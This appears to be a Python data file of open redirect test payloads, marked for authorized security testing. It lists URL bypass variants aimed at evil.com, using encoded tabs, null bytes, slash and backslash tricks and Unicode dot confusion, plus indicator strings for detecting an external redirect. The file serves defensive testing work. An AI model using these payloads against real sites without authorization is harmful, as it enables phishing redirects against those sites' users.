"""
Open Redirect Payload Dataset
For authorized security testing only.
"""

PAYLOADS = [
    "http://evil.com",
    "https://evil.com",
    "//evil.com",
    "/\\evil.com",
    "/%09/evil.com",
    "//%09/evil.com",
    "///evil.com",
    "////evil.com",
    "http://evil.com%00.example.com",
    "http://evil.com?.example.com",
    "http://evil.com#.example.com",
    "https://evil.com%E3%80%82example.com",
    "http://evil%00.com",
    "http://evil.com/",
    "http://evil.com\\@example.com",
]

# Domains to check for in redirect location
EXTERNAL_INDICATORS = [
    "evil.com", "attacker", "evil",
]
